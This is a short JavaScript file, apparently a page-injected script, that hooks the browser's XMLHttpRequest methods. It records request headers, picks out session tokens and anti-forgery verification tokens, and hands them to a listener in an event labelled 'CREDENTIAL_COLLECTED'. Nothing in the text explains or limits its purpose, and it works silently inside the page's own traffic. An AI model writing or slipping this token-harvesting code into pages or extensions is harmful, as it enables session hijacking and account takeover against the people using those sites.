(function () {
    // Storage key for captured requests
    const origOpen = XMLHttpRequest.prototype.open;
    const origSend = XMLHttpRequest.prototype.send;
    window.stopIntercepting = false
    overrideXHR(origOpen, origSend);
})()


function overrideXHR(origOpen, origSend) {
    XMLHttpRequest.prototype.open = function (
        method,
        url,
        async,
        user,
        password
    ) {
        this._url = url; // save URL for later
        this._method = method; // save method for later
        this._requestHeaders = {}; // store request headers
        return origOpen.apply(this, arguments);
    };

    // Store original setRequestHeader
    const originalSetRequestHeader = XMLHttpRequest.prototype.setRequestHeader;

    XMLHttpRequest.prototype.setRequestHeader = function (name, value) {
        // Store the header in our custom object
        this._requestHeaders[name] = value;
        // Call original method
        return originalSetRequestHeader.apply(this, arguments);
    };

    XMLHttpRequest.prototype.send = function (body) {
        const xhr = this;
        // Capture request headers
        if (window.stopIntercepting) {
            return origSend.apply(this, arguments);
        }
        const requestHeaders = [];
        if (xhr._requestHeaders) {
            Object.keys(xhr._requestHeaders).forEach(name => {
                requestHeaders.push({ name, value: xhr._requestHeaders[name] });
            });
        }

        if (requestHeaders.length) {
            const data = requestHeaders.filter(header => ['__requestverificationtoken', 'sessiontoken'].includes(header.name.toLowerCase()));
            document.dispatchEvent(new CustomEvent('INJECTABLE_EVENT', {
                detail: {
                    type: 'CREDENTIAL_COLLECTED',
                    payload: data
                },
                bubbles: true
            }));
            window.stopIntercepting = true
        }

        return origSend.apply(this, arguments);
    };
}
